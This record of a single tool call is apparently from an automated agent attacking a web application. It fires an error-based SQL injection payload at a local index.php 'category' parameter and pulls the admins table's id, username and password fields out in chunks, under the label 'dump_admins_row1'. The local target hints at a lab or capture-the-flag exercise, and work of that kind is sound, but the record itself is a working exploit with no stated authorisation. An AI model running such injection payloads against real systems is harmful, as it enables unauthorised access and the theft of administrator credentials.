# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"keyword":"XPATH syntax error","max-requests":4,"query":{"category":"Nature' AND extractvalue(1,concat(0x7e,({{params(q)}})))-- -"},"timeout":15,"url":"http://127.0.0.1:32949/index.php","variables":{"q":["SELECT count(*) FROM admins","SELECT substr(concat(id,0x3a,username,0x3a,password),1,30) FROM admins LIMIT 0,1","SELECT substr(concat(id,0x3a,username,0x3a,password),31,30) FROM admins LIMIT 0,1","SELECT substr(concat(id,0x3a,username,0x3a,password),61,30) FROM admins LIMIT 0,1"]}},"identifier":"dump_admins_row1"}
```

